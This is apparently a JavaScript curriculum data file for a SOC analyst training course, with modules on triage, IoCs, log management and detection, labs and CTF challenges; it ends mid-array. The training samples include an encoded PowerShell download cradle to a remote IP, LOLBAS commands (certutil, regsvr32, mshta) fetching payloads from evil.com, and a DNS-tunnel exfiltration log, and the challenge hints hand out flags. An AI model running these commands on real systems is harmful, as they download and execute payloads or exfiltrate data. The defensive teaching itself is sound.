// CyberSOC Academy Master Pathway - 8 Enterprise Modules Curriculum Data
// Curriculum aligned with official SOC Analyst certification standards:
// Module 01: Security Operations and Management
// Module 02: Understanding Cyber Threats, IoCs, and Attack Methodology
// Module 03: Log Management
// Module 04: Incident Detection and Triage
// Module 05: Proactive Threat Detection
// Module 06: Incident Response
// Module 07: Forensic Investigation and Malware Analysis
// Module 08: SOC for Cloud Environments
// Author: Mohammed Moshii (CSA, CEH, NASA Hall of Fame)

export const SOC_MODULES = [
  {
    id: "soc-mod-01",
    slug: "security-operations-management",
    moduleNumber: "01",
    title: "Security Operations and Management",
    category: "core",
    categoryLabel: "Core Operations",
    status: "completed",
    progress: 100,
    difficulty: "Beginner",
    duration: "45 Mins",
    slideCount: 11,
    labCount: "3 Labs Completed (3/3)",
    tags: ["SOC Models", "NIST SP 800-61", "SLA & Metrics"],
    skills: ["SOC Architecture", "Alert Triage", "MTTD & MTTR Metrics", "NIST SP 800-61", "Escalation SOPs"],
    summary: "Establish defense operations foundation: SOC models, tier escalations, RFC 2828 taxonomy, MTTD/MTTR metrics, and NIST SP 800-61 workflows.",

    slides: [
      { id: 1, title: "SOC Analyst 2026", image: "/soc-slides/module-01/1.png" },
      { id: 2, title: "SOC Models", image: "/soc-slides/module-01/2.png" },
      { id: 3, title: "People, Processes, Technology", image: "/soc-slides/module-01/3.png" },
      { id: 4, title: "SOC Team Structure", image: "/soc-slides/module-01/4.png" },
      { id: 5, title: "Analyst Career Path", image: "/soc-slides/module-01/5.png" },
      { id: 6, title: "Event Management", image: "/soc-slides/module-01/6.png" },
      { id: 7, title: "Incident Management", image: "/soc-slides/module-01/7.png" },
      { id: 8, title: "Detection Outcomes", image: "/soc-slides/module-01/8.png" },
      { id: 9, title: "SOC Metrics", image: "/soc-slides/module-01/9.png" },
      { id: 10, title: "SOC Tools", image: "/soc-slides/module-01/10.png" },
      { id: 11, title: "Common Threat Types", image: "/soc-slides/module-01/11.png" }
    ],

    theory: {
      overview: "Security Operations Centers operate on strict analytical workflows. In this module, we examine how enterprise telemetry converges into the SIEM and how a Tier 1 SOC analyst approaches incoming alerts methodically.",
      sections: [
        {
          heading: "1. The 5-Step Alert Verification Framework",
          content: "When an alert pops in the SIEM dashboard, never jump to conclusions. Follow the 5-step investigative framework:",
          steps: [
            "1. Source & Destination Analysis: What IP or process initiated the connection? Is it internal, external, RFC1918 private, or known CDN?",
            "2. User & Host Context: Is the user a standard finance employee or a Domain Admin? Why is a marketing workstation running PowerShell encoded commands at 3:00 AM?",
            "3. Reputation & Threat Intel Lookup: Check file hashes (SHA256) on VirusTotal, AlienVault OTX, and IP reputation on AbuseIPDB.",
            "4. Temporal Proximity (Log Pivoting): What happened 5 minutes BEFORE the alert and 5 minutes AFTER? Look for follow-up network sockets or file writes.",
            "5. Disposition & Action: Mark as Confirmed True Positive (Escalate to Tier 2) or False Positive (Document for detection engineering tuning)."
          ]
        },
        {
          heading: "2. Alert Prioritization & Severity Scoring",
          content: "SOC triage queues prioritize alerts using Criticality and Impact matrices:",
          table: {
            headers: ["Severity", "Expected SLA", "Examples", "Initial Action"],
            rows: [
              ["Critical (P1)", "< 15 Mins", "Active Ransomware, Domain Controller DCSync, EDR Tampering", "Immediate host isolation, sever network socket, notify CISO"],
              ["High (P2)", "< 30 Mins", "Mimikatz memory dump, C2 beaconing, Multiple failed logins followed by success", "Verify process tree, freeze account credentials, isolate host"],
              ["Medium (P3)", "< 2 Hours", "Port scan against DMZ, Unsigned executable in Temp dir, Policy violation", "Query host logs, analyze hash, check if authorized admin tool"],
              ["Low / Info (P4)", "< 24 Hours", "New USB device plugged in, Single failed login attempt", "Log for audit trail, close after contextual review"]
            ]
          }
        }
      ]
    },

    lab: {
      title: "Interactive Alert Triage Simulator",
      scenario: "Your SIEM queue has just flagged three concurrent security events on workstation 'WS-FINANCE-04'. Investigate the alerts, decode payloads, prioritize the incident, and determine if an active attacker has compromised the host.",
      type: "alert-triage-sim",
      alerts: [
        {
          id: "ALT-9021",
          severity: "HIGH",
          timestamp: "2026-11-26 02:14:19 UTC",
          rule: "Suspicious PowerShell EncodedCommand Execution",
          host: "WS-FINANCE-04 (192.168.10.45)",
          user: "corp\\sarah.connor",
          details: "powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAiaAB0AHQAcAA6AC8ALwAxADkANQAuADIAMAAxAC4AMQAwAC4AMQA0ADoAOAAwADgAMAAvAG0AYQB0AHIAaQB4AC4AcABzADEAIgApAA==",
          status: "Pending Investigation"
        },
        {
          id: "ALT-9022",
          severity: "CRITICAL",
          timestamp: "2026-11-26 02:15:02 UTC",
          rule: "Outbound Network Socket to Known Cobalt Strike C2",
          host: "WS-FINANCE-04 (192.168.10.45)",
          user: "corp\\sarah.connor",
          details: "Established TCP connection to 195.201.10.14:8080 (Threat Feed Tag: CobaltStrike_MalleableC2)",
          status: "Pending Investigation"
        },
        {
          id: "ALT-9023",
          severity: "LOW",
          timestamp: "2026-11-26 02:16:30 UTC",
          rule: "Antivirus Definition Update Successful",
          host: "WS-FINANCE-04 (192.168.10.45)",
          user: "SYSTEM",
          details: "Windows Defender Engine updated signatures to version 1.401.882.0",
          status: "Pending Investigation"
        }
      ],
      taskInstructions: "1. Decode the Base64 command from ALT-9021.\n2. Correlate with ALT-9022 to identify the C2 IP.\n3. Decide whether this is a True Positive and extract the malicious downloaded script filename."
    },

    challenge: {
      question: "Base64 decode the PowerShell command in ALT-9021. What is the full URL or script name downloaded by the attacker?",
      targetKey: "matrix.ps1",
      flag: "flag{s0c_t1er1_tr1age_mast3red}",
      hint: "Look at the decoded payload: IEX (New-Object Net.WebClient).DownloadString('http://195.201.10.14:8080/matrix.ps1'). The flag is flag{s0c_t1er1_tr1age_mast3red}",
      points: 150
    }
  },

  {
    id: "soc-mod-02",
    slug: "understanding-cyber-threats-iocs",
    moduleNumber: "02",
    title: "Understanding Cyber Threats, IoCs, and Attack Methodology",
    category: "core",
    categoryLabel: "Core Operations",
    status: "completed",
    progress: 100,
    difficulty: "Intermediate",
    duration: "60 Mins",
    slideCount: 10,
    labCount: "5 Labs Completed (5/5)",
    tags: ["Cyber Defence Frameworks", "Pyramid of Pain", "MITRE ATT&CK"],
    skills: ["Pyramid of Pain", "Cyber Kill Chain", "Diamond Model", "MITRE ATT&CK", "Threat Intelligence"],
    summary: "Master Cyber Defence Frameworks: Pyramid of Pain, Lockheed Martin Cyber Kill Chain, Diamond Model meta-features, MITRE ATT&CK mapping, and IoC methodology.",

    slideSections: [
      {
        id: "cyber-defence-frameworks",
        title: "Cyber Defence Frameworks",
        slides: [
          { id: 11, title: "Cyber Defence Frameworks", image: "/soc-slides/module-02/cyber-defence-frameworks/11.png" },
          { id: 12, title: "Pyramid of Pain — Hashing & IP (Fast Flux)", image: "/soc-slides/module-02/cyber-defence-frameworks/12.png" },
          { id: 13, title: "Pyramid of Pain — DNS (Punycode)", image: "/soc-slides/module-02/cyber-defence-frameworks/13.png" },
          { id: 14, title: "Pyramid of Pain — DNS (URL Shorteners)", image: "/soc-slides/module-02/cyber-defence-frameworks/14.png" },
          { id: 15, title: "Pyramid of Pain — Host Artifacts", image: "/soc-slides/module-02/cyber-defence-frameworks/15.png" },
          { id: 16, title: "Pyramid of Pain — Network Artifacts", image: "/soc-slides/module-02/cyber-defence-frameworks/16.png" },
          { id: 17, title: "Cyber Kill Chain", image: "/soc-slides/module-02/cyber-defence-frameworks/17.png" },
          { id: 18, title: "Diamond Model Overview", image: "/soc-slides/module-02/cyber-defence-frameworks/18.png" },
          { id: 19, title: "Diamond Model — Event Meta-features", image: "/soc-slides/module-02/cyber-defence-frameworks/19.png" },
          { id: 20, title: "MITRE ATT&CK — Real Scenario (T1555)", image: "/soc-slides/module-02/cyber-defence-frameworks/20.png" }
        ]
      }
    ],

    slides: [],

    theory: {
      overview: "Understanding adversary attack methodology and Indicators of Compromise enables defenders to anticipate threat actor movements before sensitive assets are breached.",
      sections: [
        {
          heading: "1. Core Protocol Indicators & Threat Signals",
          content: "Attackers blend in with legitimate network noise. Below are the key protocol features every SOC analyst checks:",
          table: {
            headers: ["Protocol", "Normal Behavior", "Malicious Anomaly Indicator"],
            rows: [
              ["DNS (Port 53)", "Short queries (<25 chars), mostly A/AAAA, low frequency", "Length > 50 chars, high entropy, repeated TXT queries, high failure rate"],
              ["HTTP (Port 80)", "Standard browser User-Agents, GET requests dominant", "Weird User-Agent ('curl/7.68', 'Go-http-client'), repetitive POST requests with small payloads"],
              ["HTTPS / TLS (Port 443)", "Valid CA certs, known SNIs, standard JA3 signatures", "Self-signed certificates, missing SNI, mismatched domain names, untrusted root CAs"],
              ["SMB (Port 445)", "Internal file shares, printer traffic, domain auth", "PsExec lateral movement (`IPC$`, `ADMIN$`), `svcctl` named pipe calls"]
            ]
          }
        }
      ]
    },

    lab: {
      title: "Interactive Wireshark Stream Inspector",
      scenario: "A sensor flagged high DNS request volume from host '10.0.5.22'. Inspect the captured network packet log below to determine the exfiltrated sensitive string.",
      type: "network-packet-sim",
      packets: [
        { no: 101, time: "14:22:01.102", src: "10.0.5.22", dst: "8.8.8.8", proto: "DNS", info: "Standard query 0x01a2 A google.com" },
        { no: 102, time: "14:22:01.144", src: "8.8.8.8", dst: "10.0.5.22", proto: "DNS", info: "Standard query response 0x01a2 A 142.250.180.206" },
        { no: 103, time: "14:22:15.301", src: "10.0.5.22", dst: "1.1.1.1", proto: "DNS", info: "Standard query 0x4b90 TXT c2VjcmV0X3Byb2plY3RfeF8yMDI2.tunnel.apt-phantom.org" },
        { no: 104, time: "14:22:16.890", src: "10.0.5.22", dst: "1.1.1.1", proto: "DNS", info: "Standard query 0x4b91 TXT ZGF0YV9leGZpbHRyYXRlZF9jb21wbGV0ZQ==.tunnel.apt-phantom.org" },
        { no: 105, time: "14:22:30.012", src: "10.0.5.22", dst: "192.168.1.1", proto: "ARP", info: "Who has 10.0.5.1? Tell 10.0.5.22" }
      ],
      taskInstructions: "1. Notice Packet 103 and 104 querying 'tunnel.apt-phantom.org'.\n2. Base64 decode the subdomain string in Packet 103: 'c2VjcmV0X3Byb2plY3RfeF8yMDI2'.\n3. Uncover the secret keyword being exfiltrated."
    },

    challenge: {
      question: "What is the decoded plaintext message hidden inside the DNS TXT query in Packet 103?",
      targetKey: "secret_project_x_2026",
      flag: "flag{dns_tunn3l_3xf1ltrat10n_d3t3ct3d}",
      hint: "Base64 decode 'c2VjcmV0X3Byb2plY3RfeF8yMDI2' to get 'secret_project_x_2026'. The flag is flag{dns_tunn3l_3xf1ltrat10n_d3t3ct3d}",
      points: 150
    }
  },

  {
    id: "soc-mod-03",
    slug: "log-management",
    moduleNumber: "03",
    title: "Log Management",
    category: "siem",
    categoryLabel: "SIEM & Telemetry",
    status: "completed",
    progress: 100,
    difficulty: "Intermediate",
    duration: "55 Mins",
    slideCount: 38,
    labCount: "2 TryHackMe Rooms",
    tags: ["Log Pipeline", "System Auditing", "ELK Stack"],
    skills: ["Windows Event Logs", "System Auditing", "ELK Stack Architecture", "Elastic Agent", "KQL Log Filtering"],
    summary: "Master centralized log collection, Windows file system auditing, Event ID 4663 verification, and setting up Elastic Cloud, Fleet, and Elastic Agent telemetry pipelines.",

    slideSections: [
      {
        id: "system-auditing",
        title: "System Auditing",
        slides: [
          { id: 11, title: "Enable File System Auditing (secpol.msc)", image: "/soc-slides/module-03/system-auditing/11.png" },
          { id: 12, title: "Advanced Audit Policy Configuration", image: "/soc-slides/module-03/system-auditing/12.png" },
          { id: 13, title: "Object Access — Audit File System", image: "/soc-slides/module-03/system-auditing/13.png" },
          { id: 14, title: "Enable Success & Failure Auditing (auditpol)", image: "/soc-slides/module-03/system-auditing/14.png" },
          { id: 15, title: "Create File & Rule Target (cysa.conf)", image: "/soc-slides/module-03/system-auditing/15.png" },
          { id: 16, title: "Security Properties → Advanced Auditing", image: "/soc-slides/module-03/system-auditing/16.png" },
          { id: 17, title: "Select Auditing Principal", image: "/soc-slides/module-03/system-auditing/17.png" },
          { id: 18, title: "Configure Basic Auditing Permissions", image: "/soc-slides/module-03/system-auditing/18.png" },
          { id: 19, title: "Configure Advanced Auditing Permissions", image: "/soc-slides/module-03/system-auditing/19.png" },
          { id: 20, title: "Edit the Monitored File (cysa.conf)", image: "/soc-slides/module-03/system-auditing/20.png" },
          { id: 21, title: "Event Viewer Security Log (Event ID 4663)", image: "/soc-slides/module-03/system-auditing/21.png" }
        ]
      },
      {
        id: "elk-stack",
        title: "Elastic (ELK) Stack",
        slides: [
          { id: 25, title: "The Elastic (ELK) Stack", image: "/soc-slides/module-03/elk-stack/25.png" },
          { id: 26, title: "Elasticsearch — Core Capabilities", image: "/soc-slides/module-03/elk-stack/26.png" },
          { id: 27, title: "Logstash — Ingestion Pipeline", image: "/soc-slides/module-03/elk-stack/27.png" },
          { id: 28, title: "Kibana — Visual Intelligence", image: "/soc-slides/module-03/elk-stack/28.png" },
          { id: 29, title: "Beats — Lightweight Shippers", image: "/soc-slides/module-03/elk-stack/29.png" },
          { id: 30, title: "Beats vs. Logstash", image: "/soc-slides/module-03/elk-stack/30.png" }
        ]
      },
      {
        id: "setup-elasticsearch",
        title: "Setup Elastic Search",
        slides: [
          { id: 28, title: "Log in to Elastic Cloud", image: "/soc-slides/module-03/setup-elasticsearch/28.png" },
          { id: 29, title: "Create Hosted Deployment", image: "/soc-slides/module-03/setup-elasticsearch/29.png" },
          { id: 30, title: "Select Elasticsearch Solution View", image: "/soc-slides/module-03/setup-elasticsearch/30.png" },
          { id: 31, title: "Configure Deployment Name & Cloud Region", image: "/soc-slides/module-03/setup-elasticsearch/31.png" },
          { id: 32, title: "Save Deployment Credentials", image: "/soc-slides/module-03/setup-elasticsearch/32.png" },
          { id: 33, title: "Get Started & Open Deployment Management", image: "/soc-slides/module-03/setup-elasticsearch/33.png" },
          { id: 34, title: "Open Integrations Server", image: "/soc-slides/module-03/setup-elasticsearch/34.png" },
          { id: 35, title: "Launch Fleet Management", image: "/soc-slides/module-03/setup-elasticsearch/35.png" },
          { id: 36, title: "Fleet Dashboard — Add New Agent", image: "/soc-slides/module-03/setup-elasticsearch/36.png" },
          { id: 37, title: "Create Agent Policy (win7)", image: "/soc-slides/module-03/setup-elasticsearch/37.png" },
          { id: 38, title: "Windows PowerShell Agent Install Command", image: "/soc-slides/module-03/setup-elasticsearch/38.png" },
          { id: 39, title: "Run Elastic Agent Installer & Accept License", image: "/soc-slides/module-03/setup-elasticsearch/39.png" },
          { id: 40, title: "Agent Enrollment Confirmed", image: "/soc-slides/module-03/setup-elasticsearch/40.png" },
          { id: 41, title: "Verify Healthy Enrolled Host (MOSHII)", image: "/soc-slides/module-03/setup-elasticsearch/41.png" },
          { id: 42, title: "Metrics System Overview Dashboard", image: "/soc-slides/module-03/setup-elasticsearch/42.png" },
          { id: 43, title: "Windows Overview Security Events Dashboard", image: "/soc-slides/module-03/setup-elasticsearch/43.png" },
          { id: 44, title: "Open Deployment from Elastic Cloud Home", image: "/soc-slides/module-03/setup-elasticsearch/44.png" },
          { id: 45, title: "Open Discover in Elasticsearch", image: "/soc-slides/module-03/setup-elasticsearch/45.png" },
          { id: 46, title: "Select logs-* Data View", image: "/soc-slides/module-03/setup-elasticsearch/46.png" },
          { id: 47, title: "View Ingested Agent Logs", image: "/soc-slides/module-03/setup-elasticsearch/47.png" },
          { id: 48, title: "Filter Logs with KQL (host.hostname : \"MOSHII\")", image: "/soc-slides/module-03/setup-elasticsearch/48.png" }
        ]
      }
    ],

    slides: [],

    theory: {
      overview: "Effective log management transforms massive streams of disparate system events into structured, searchable intelligence.",
      sections: [
        {
          heading: "1. LOLBAS Cheat Sheet for SOC Log Review",
          content: "Attackers use pre-installed Windows utilities to bypass antivirus. Look for these exact flags in log files:",
          table: {
            headers: ["Binary", "Legitimate Purpose", "Adversary Usage Syntax"],
            rows: [
              ["certutil.exe", "Certificate management", "certutil.exe -urlcache -split -f http://evil.com/m.exe C:\\Temp\\m.exe"],
              ["bitsadmin.exe", "Background intelligent transfer", "bitsadmin /transfer job /download /priority normal http://... C:\\file.exe"],
              ["mshta.exe", "Execute Microsoft HTML apps", "mshta.exe vbscript:Close(Execute(\"GetObject(\"\"script:http://...\")\"))"],
              ["regsvr32.exe", "Register DLLs in Registry", "regsvr32 /u /n /s /i:http://evil.com/payload.sct scrobj.dll (Squiblydoo)"],
              ["wmic.exe", "Windows Management Instrumentation", "wmic process call create \"powershell.exe -enc ...\""]
            ]
          }
        }
      ]
    },

    lab: {
      title: "TryHackMe SIEM Labs — Splunk & ELK",
      scenario: "Click either TryHackMe room logo below to launch the Splunk or ELK (Elastic Stack) lab in a new tab.",
      type: "tryhackme-rooms",
      rooms: [
        {
          id: "splunk-siem",
          tool: "Splunk",
          platform: "TryHackMe",
          title: "Log Analysis with SIEM",
          description: "Analyze centralized Windows, Linux, and web event logs using Splunk SIEM queries.",
          url: "https://tryhackme.com/room/loganalysiswithsiem",
          logo: "/soc-labs/module-03/splunk-loganalysiswithsiem.png",
          accent: "#38bdf8"
        },
        {
          id: "elk-servidae",
          tool: "ELK",
          platform: "TryHackMe",
          title: "Servidae",
          description: "Investigate compromised workstation telemetry logs inside Elastic Stack (ELK) and Kibana.",
          url: "https://tryhackme.com/room/servidae",
          logo: "/soc-labs/module-03/elk-servidae.png",
          accent: "#10b981"
        }
      ]
    },

    challenge: null
  },

  {
    id: "soc-mod-04",
    slug: "incident-detection-and-triage",
    moduleNumber: "04",
    title: "Incident Detection and Triage",
    category: "siem",
    categoryLabel: "SIEM & Telemetry",
    status: "active",
    progress: 60,
    difficulty: "Advanced",
    duration: "65 Mins",
    slideCount: 22,
    labCount: "3 / 6 Labs Completed",
    tags: ["Alert Triage", "SIEM Correlation", "Splunk SPL"],
    skills: ["Splunk SPL", "Correlation Rules", "False Positive Triage", "Alert Prioritization", "Rule Tuning"],
    summary: "Detect suspicious activity via SIEM correlation rules, perform rapid alert triage, eliminate false positives, and validate true positive intrusions.",

    slides: [
      {
        id: 1,
        title: "The SIEM: Aggregation to Intelligence",
        subtitle: "Search, Correlate, Alert, and Automate",
        bullets: [
          "Security Information and Event Management (SIEM) aggregates logs from thousands of endpoints, servers, firewalls, and cloud assets.",
          "Leading platforms: Splunk Enterprise Security, Elastic Security, Microsoft Sentinel, IBM QRadar.",
          "Core mechanism: Indexing raw logs ➔ Normalizing with Common Information Model (CIM) ➔ Running Scheduled Correlation Searches ➔ Firing Notable Events."
        ],
        diagram: `
 [ Endpoints ]  [ Firewalls ]  [ Active Directory ]  [ AWS/Azure ]
       │              │                 │                  │
       └──────────────┴────────┬────────┴──────────────────┘
                               ▼
                 [ Universal Forwarders ]
                               ▼
               [ Splunk Indexers / Data Pipeline ]
                               ▼
          [ Splunk Search Head + Correlation Searches ]
                               ▼
               [ SOC Alert Queue / Notable Events ]`
      },
      {
        id: 2,
        title: "Splunk SPL Syntax Essentials",
        subtitle: "The Pipe Pipeline: index, stats, eval, and where",
        bullets: [
          "`index=winsec EventCode=4625`: Search Windows security logs for failed logons.",
          "`| stats count by user, src_ip`: Aggregate results into a table counting attempts per user and IP.",
          "`| where count > 10`: Filter for high-frequency failures indicating brute-force.",
          "`| lookup threat_intel_feed ip AS src_ip OUTPUT is_malicious`: Enrich data in real time against threat lists."
        ],
        diagram: `
 index=winsec EventCode=4625
       │
       ▼ | stats count by user, src_ip
       │
       ▼ | where count > 10
       │
       ▼ [ ALERT FIRED: Password Spraying Detected! ]`
      },
      {
        id: 3,
        title: "Detecting Password Spraying vs Brute Force",
        subtitle: "Understanding Adversary Authentication Tactic Differences",
        bullets: [
          "Brute Force: 1 User Account attacked with 10,000 different passwords (causes rapid account lockout).",
          "Password Spraying: 10,000 User Accounts attacked with 1 or 2 common passwords (e.g. `Winter2026!`) over hours to avoid lockouts.",
          "Detection Logic for Spraying: Count distinct users failing authentication from a single source IP within a rolling time window (`dc(user) > 20`)."
        ]
      },
      {
        id: 4,
        title: "Statistical Anomaly Triage in SIEM",
        subtitle: "Outlier Detection for Beaconing & Lateral Movements",
        bullets: [
          "Adversaries customize beacon jitter to evade static timer alerts.",
          "Use statistical commands `eventstats avg(count) as avg_c, stdev(count) as std_c by src_ip, dest_ip`.",
          "Filter for low standard deviation indicating tight automated loops.",
          "Cross-reference destination IPs against VirusTotal and AbuseIPDB feeds."
        ]
      }
    ],

    theory: {
      overview: "Detection engineers construct the rules that power modern SOC defense. Here is the operational blueprint for Splunk SPL and Sigma rule deployment.",
      sections: [
        {
          heading: "1. Production Splunk Detection Queries",
          content: "Use these vetted detection queries in your security environment:",
          codeBlock: `# 1. Detect Suspicious Account Created Outside Business Hours
index=winsec EventCode=4720 
| eval Hour=strftime(_time, "%H") 
| where Hour < 6 OR Hour > 20 
| stats count by TargetUserName, SubjectUserName, ComputerName

# 2. Detect Password Spraying Attempt
index=winsec EventCode=4625 
| stats count dc(user) as UniqueUsers by src_ip 
| where UniqueUsers > 15 AND count > 25

# 3. Detect Clearing of Security Event Logs (Anti-Forensics)
index=winsec EventCode=1102 OR EventCode=104
| table _time, ComputerName, user, Message`
        }
      ]
    },

    lab: {
      title: "Interactive Splunk Terminal Query Lab",
      scenario: "Run live Splunk SPL queries against an indexed corporate dataset to identify a compromised account being used for data staging and unmask password sprayers.",
      type: "splunk-query-sim",
      dataset: [
        { _time: "2026-11-26 03:01", index: "winsec", eventCode: 4625, user: "j.doe", src_ip: "185.220.101.4", action: "Failed Login" },
        { _time: "2026-11-26 03:02", index: "winsec", eventCode: 4625, user: "m.smith", src_ip: "185.220.101.4", action: "Failed Login" },
        { _time: "2026-11-26 03:03", index: "winsec", eventCode: 4625, user: "b.wayne", src_ip: "185.220.101.4", action: "Failed Login" },
        { _time: "2026-11-26 03:04", index: "winsec", eventCode: 4624, user: "b.wayne", src_ip: "185.220.101.4", action: "Successful Login!" }
      ],
      taskInstructions: "1. Identify the external IP spraying passwords.\n2. Note which account was successfully compromised after 3 failed attempts.\n3. The compromised username is the key to solving the challenge."
    },

    challenge: {
      question: "Which username was successfully breached by IP 185.220.101.4 after the password spray in the lab?",
      targetKey: "b.wayne",
      flag: "flag{spl_qu3ry_brut3f0rc3_unmask3d}",
      hint: "Look at the successful EventCode 4624 from 185.220.101.4. The username is b.wayne. The flag is flag{spl_qu3ry_brut3f0rc3_unmask3d}",
      points: 150
    }
  },

  {
    id: "soc-mod-05",
    slug: "proactive-threat-detection",
    moduleNumber: "05",
    title: "Proactive Threat Detection",
    category: "core",
    categoryLabel: "Threat Hunting",
    status: "locked",
    progress: 0,
    difficulty: "Advanced",
    duration: "50 Mins",
    slideCount: 112,
    labCount: "4 Cyber Labs",
    tags: ["YARA Signatures", "Wireshark Forensics", "MISP Threat Intel"],
    skills: ["YARA Rules", "Wireshark PCAP Analysis", "MISP Threat Sharing", "IOC Enrichment", "Threat Hunting"],
    summary: "Master YARA pattern-matching rules, Wireshark deep packet forensics, and MISP threat intelligence sharing for proactive hunting.",

    slideSections: [
      {
        id: "yara",
        title: "YARA",
        slides: [
          { id: 1, title: "Threat Hunting & Pattern Matching with YARA", image: "/soc-slides/module-05/yara/01.png" },
          { id: 2, title: "Agenda — YARA Training Outline", image: "/soc-slides/module-05/yara/02.png" },
          { id: 3, title: "Who or What is YARA", image: "/soc-slides/module-05/yara/03.png" },
          { id: 4, title: "YARA — Acronym & Overview", image: "/soc-slides/module-05/yara/04.png" },
          { id: 5, title: "YARA Creator — Victor M. Alvarez (@plusvic)", image: "/soc-slides/module-05/yara/05.png" },
          { id: 6, title: "YARA Workflow & CLI Usage", image: "/soc-slides/module-05/yara/06.png" },
          { id: 7, title: "Structural Anatomy of a Custom Detection Rule", image: "/soc-slides/module-05/yara/07.png" },
          { id: 8, title: "Strings — The First Door", image: "/soc-slides/module-05/yara/08.png" },
          { id: 9, title: "Strings Tool Output (moshii.dll)", image: "/soc-slides/module-05/yara/09.png" },
          { id: 10, title: "Strings — IP Pattern & Regex Search", image: "/soc-slides/module-05/yara/10.png" },
          { id: 11, title: "Why Does Malware Use Strings?", image: "/soc-slides/module-05/yara/11.png" },
          { id: 12, title: "Power of Strings", image: "/soc-slides/module-05/yara/12.png" },
          { id: 13, title: "File vs Directory Scanning with YARA", image: "/soc-slides/module-05/yara/13.png" },
          { id: 14, title: "Rule Find_IPs — Regex with Modifiers", image: "/soc-slides/module-05/yara/14.png" },
          { id: 15, title: "Scanning Single File (yara -w -s)", image: "/soc-slides/module-05/yara/15.png" },
          { id: 16, title: "Recursive Directory Scan (yara -w -s -r)", image: "/soc-slides/module-05/yara/16.png" },
          { id: 17, title: "Using hash Module (hash.sha1)", image: "/soc-slides/module-05/yara/17.png" },
          { id: 18, title: "Executing Hash Rule (Detect_Actual_File_By_Hash)", image: "/soc-slides/module-05/yara/18.png" },
          { id: 19, title: "YARA Rule Design Tips (DSL Overview)", image: "/soc-slides/module-05/yara/19.png" },
          { id: 20, title: "YARA Built-in Modules (PE, ELF, Cuckoo)", image: "/soc-slides/module-05/yara/20.png" },
          { id: 21, title: "The Modifiers (nocase, ascii, wide)", image: "/soc-slides/module-05/yara/21.png" },
          { id: 22, title: "Modifier Deep Dive — ASCII", image: "/soc-slides/module-05/yara/22.png" },
          { id: 23, title: "Modifier Deep Dive — WIDE (UTF-16)", image: "/soc-slides/module-05/yara/23.png" },
          { id: 24, title: "Combined Rule Example (Itqan_Rule)", image: "/soc-slides/module-05/yara/24.png" },
          { id: 25, title: "VirusTotal Inspection (putty.rar)", image: "/soc-slides/module-05/yara/25.png" },
          { id: 26, title: "Custom Rule — Detect_Malicious_PowerShell_Payload", image: "/soc-slides/module-05/yara/26.png" },
          { id: 27, title: "Scanning Malicious Binary (putty.exe)", image: "/soc-slides/module-05/yara/27.png" },
          { id: 28, title: "Extracting Encoded PowerShell String", image: "/soc-slides/module-05/yara/28.png" },
          { id: 29, title: "Spotting Base64 & GzipStream Decompression", image: "/soc-slides/module-05/yara/29.png" },
          { id: 30, title: "Decoding Payload in CyberChef", image: "/soc-slides/module-05/yara/30.png" },
          { id: 31, title: "YARA Rule Naming Convention", image: "/soc-slides/module-05/yara/31.png" },
          { id: 32, title: "Auto-Generating Rules (yarGen & AI)", image: "/soc-slides/module-05/yara/32.png" },
          { id: 33, title: "Quick Analysis Pipeline (VirusTotal, YARA, KLara)", image: "/soc-slides/module-05/yara/33.png" },
          { id: 34, title: "GReAT's KLara Project Overview", image: "/soc-slides/module-05/yara/34.png" },
          { id: 35, title: "KLara Web Interface — Current Jobs", image: "/soc-slides/module-05/yara/35.png" },
          { id: 36, title: "KLara — Submitting Rules & Security Test", image: "/soc-slides/module-05/yara/36.png" },
          { id: 37, title: "KLara — Job Management & Tag Deletion", image: "/soc-slides/module-05/yara/37.png" },
          { id: 38, title: "KLara — Outbound Callback Inspection", image: "/soc-slides/module-05/yara/38.png" },
          { id: 39, title: "KLara — Stored Event Verification", image: "/soc-slides/module-05/yara/39.png" }
        ]
      },
      {
        id: "wireshark",
        title: "Wireshark",
        slides: [
          { id: 40, title: "Wireshark for Cyber Security", image: "/soc-slides/module-05/wireshark/40.png" },
          { id: 41, title: "Agenda — Wireshark Threat Hunting", image: "/soc-slides/module-05/wireshark/41.png" },
          { id: 42, title: "Create Your Threat-Hunting Profile", image: "/soc-slides/module-05/wireshark/42.png" },
          { id: 43, title: "Profile Context Menu (New / Switch to)", image: "/soc-slides/module-05/wireshark/43.png" },
          { id: 44, title: "Wireshark Configuration Profiles Dialog", image: "/soc-slides/module-05/wireshark/44.png" },
          { id: 45, title: "Creating Threat-Hunter Profile", image: "/soc-slides/module-05/wireshark/45.png" },
          { id: 46, title: "Wireshark Three-Pane Workspace & Active Profile", image: "/soc-slides/module-05/wireshark/46.png" },
          { id: 47, title: "Opening Edit → Preferences", image: "/soc-slides/module-05/wireshark/47.png" },
          { id: 48, title: "Configuring Appearance → Columns", image: "/soc-slides/module-05/wireshark/48.png" },
          { id: 49, title: "Configuring Font and Colors", image: "/soc-slides/module-05/wireshark/49.png" },
          { id: 50, title: "Selecting Filter Color Palette", image: "/soc-slides/module-05/wireshark/50.png" },
          { id: 51, title: "Customizing Panes in Appearance → Layout", image: "/soc-slides/module-05/wireshark/51.png" },
          { id: 52, title: "Using Packet Diagram Pane View", image: "/soc-slides/module-05/wireshark/52.png" },
          { id: 53, title: "Setting View → Time Display Format (UTC)", image: "/soc-slides/module-05/wireshark/53.png" },
          { id: 54, title: "Cyber Kill Chain & Defensive Controls", image: "/soc-slides/module-05/wireshark/54.png" },
          { id: 55, title: "TCP Three-Way Handshake", image: "/soc-slides/module-05/wireshark/55.png" },
          { id: 56, title: "HTTP Request Methods Overview", image: "/soc-slides/module-05/wireshark/56.png" },
          { id: 57, title: "High-Impact Display Filters", image: "/soc-slides/module-05/wireshark/57.png" },
          { id: 58, title: "Display Filter Auto-Suggestions", image: "/soc-slides/module-05/wireshark/58.png" },
          { id: 59, title: "Filtering HTTP Requests (http.request)", image: "/soc-slides/module-05/wireshark/59.png" },
          { id: 60, title: "Display Filter Precedence Warning (Yellow Bar)", image: "/soc-slides/module-05/wireshark/60.png" },
          { id: 61, title: "Display Filter Boolean Operators", image: "/soc-slides/module-05/wireshark/61.png" },
          { id: 62, title: "Filtering Web Traffic (http.request or tls.handshake.type eq 1)", image: "/soc-slides/module-05/wireshark/62.png" },
          { id: 63, title: "Inspecting OpenWire HTTP Requests", image: "/soc-slides/module-05/wireshark/63.png" },
